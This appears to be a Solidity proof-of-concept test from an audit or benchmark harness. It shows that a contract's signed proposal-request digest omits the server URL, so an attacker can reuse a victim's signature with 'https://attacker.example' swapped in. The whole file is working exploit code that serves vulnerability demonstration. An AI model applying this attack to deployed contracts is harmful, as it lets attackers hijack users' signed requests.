// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_232_L04_r1 is ExhibitHarness {
    function _doAttack(
        address attacker,
        bytes32 pid,
        string memory base64RecParam,
        string memory serverURL_orig,
        string memory serverURL_attacker
    ) internal {
        uint256 pk = 0xA11CE;
        bytes32 digest = blueprint.getRequestProposalDigest(pid, base64RecParam, serverURL_orig);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        vm.prank(attacker);
        blueprint.createProjectIDAndProposalRequestWithSig(pid, base64RecParam, serverURL_attacker, sig);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        address victim = vm.addr(0xA11CE);
        address attacker = address(0xBAD);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid = keccak256("attack-project-l04");
        _doAttack(attacker, pid, "recParam", "https://victim.example", "https://attacker.example");

        assertTrue(
            blueprint.getLatestProposalRequestID(victim) != bytes32(0),
            "attack failed: serverURL is covered by EIP-712 digest"
        );
    }
}
